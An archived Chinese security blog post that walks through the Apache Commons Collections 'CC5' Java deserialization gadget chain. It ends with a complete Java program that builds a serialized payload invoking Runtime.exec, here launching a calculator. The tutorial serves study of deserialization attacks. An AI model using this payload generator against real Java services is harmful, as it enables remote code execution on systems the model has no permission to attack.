---
title: JAVA反序列化——CC5链
author: Infernity
blog_name: Infernity's Blog
blog_url: https://infernity.top/
source_url: https://infernity.top/2024/04/18/JAVA%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96-CC5%E9%93%BE
published_at: '2024-04-18'
archived_at: '2026-12-28'
category: 01-web-security
tags:
- JAVA
summary: CC5也是在CC1的路线上改了改入口类。 从AnnotationInvocationHandler.readObject改成了BadAttributeValueExpException.readObject 沿用CC1从LazyMap.get之后的部分。
  寻找在TiedMapEntry类的getValue方法也调用了g...
license: 版权归原作者所有
content_hash: sha256:14b910f4b0da4ee0abd01f33e21a46cb1cd93be2f5009ebdf9b2174970e6e7a5
---

> **原文标题**：JAVA反序列化——CC5链
> **作者 / 博客**：Infernity（[Infernity's Blog](https://infernity.top/)）
> **原文链接**：<https://infernity.top/2024/04/18/JAVA%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96-CC5%E9%93%BE>
> **发布日期**：2024-04-18 ｜ **归档日期**：2026-12-28
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

CC5也是在CC1的路线上改了改入口类。

从AnnotationInvocationHandler.readObject改成了BadAttributeValueExpException.readObject

沿用CC1从LazyMap.get之后的部分。

# 寻找

在TiedMapEntry类的getValue方法也调用了get方法：

```java
public Object getValue() {
    return map.get(key);
}
```

而本类的toString方法又调用了getValue方法：

```java
public String toString() {
    return getKey() + "=" + getValue();
}
```

在BadAttributeValueExpException的readObject方法调用了toString方法

```java
private void readObject(ObjectInputStream ois) throws IOException, ClassNotFoundException {
    ObjectInputStream.GetField gf = ois.readFields();
    Object valObj = gf.get("val", null);

    if (valObj == null) {
        val = null;
    } else if (valObj instanceof String) {
        val= valObj;
    } else if (System.getSecurityManager() == null
            || valObj instanceof Long
            || valObj instanceof Integer
            || valObj instanceof Float
            || valObj instanceof Double
            || valObj instanceof Byte
            || valObj instanceof Short
            || valObj instanceof Boolean) {
        val = valObj.toString();        //toString
    } else {
        val = System.identityHashCode(valObj) + "@" + valObj.getClass().getName();
    }
}
```

因此想办法让valObj是TiedMapEntry类的对象即可。

```java
ObjectInputStream.GetField gf = ois.readFields();
Object valObj = gf.get("val", null);
```

先调用readFields从流中读取了所有的持久化字段，然后调用get()方法得到了名字是val的字段。也就是这个：

```java
private Object val;
```

同时注意一下这个类，看一下就知道这个类其实也是可以反序列化的：

```java
public class BadAttributeValueExpException extends Exception   {
public class Exception extends Throwable {
public class Throwable implements Serializable {
```

# 构造

之前在CC6链中了解到TiedMapEntry类需要一个map对象，需要一个随便什么key。

```java
public TiedMapEntry(Map map, Object key) {
    super();
    this.map = map;
    this.key = key;
}
```

那么我们可以这样写

```java
TiedMapEntry tiedMapEntry = new TiedMapEntry(outMap,"aaa");
```

我们看一下BadAttributeValueExpException类的构造方法：

```java
public BadAttributeValueExpException (Object val) {
    this.val = val == null ? null : val.toString();
}
```

这里他需要的参数就是val，我们直接传入tiedMapEntry试试：

```java
BadAttributeValueExpException badAttributeValueExpException = new BadAttributeValueExpException(tiedMapEntry);
```

运行代码发现，在序列化的时候弹了计算器，但是在反序列化的时候并没有，这个问题已经解决过两次了，还是老方法解决：先在给BadAttributeValueExpException传参数的时候不传入tiedMapEntry对象，然后反射修改val的值为tiedMapEntry就行。

```java
BadAttributeValueExpException badAttributeValueExpException = new BadAttributeValueExpException(null);
//反射修改val的值为tiedMapEntry
Class b = Class.forName("javax.management.BadAttributeValueExpException");
Field valField = b.getDeclaredField("val");
valField.setAccessible(true);
valField.set(badAttributeValueExpException,tiedMapEntry);
```

## 给出完整CC5链：

```java
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;

import javax.management.BadAttributeValueExpException;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.util.HashMap;
import java.util.Map;

public class CC5 {
    public static void main(String[] args) throws Exception {

        //序列化InvokerTransformer，反射调用exec函数执行命令。
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
                new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null,null}),
                new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"mate-calc"})
        };
        ChainedTransformer chainedTransformer =  new ChainedTransformer(transformers);

        HashMap<Object,Object> inmap = new HashMap<>();
        Map<Object,Object> outMap = LazyMap.decorate(inmap,chainedTransformer);

        //CC5的开头
        TiedMapEntry tiedMapEntry = new TiedMapEntry(outMap,"aaa");
        BadAttributeValueExpException badAttributeValueExpException = new BadAttributeValueExpException(null);
        //反射修改val的值为tiedMapEntry
        Class b = Class.forName("javax.management.BadAttributeValueExpException");
        Field valField = b.getDeclaredField("val");
        valField.setAccessible(true);
        valField.set(badAttributeValueExpException,tiedMapEntry);

        serialize(badAttributeValueExpException);
    }

    public static void serialize(Object obj) throws IOException{
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("serialize"));
        oos.writeObject(obj);
    }
}
```
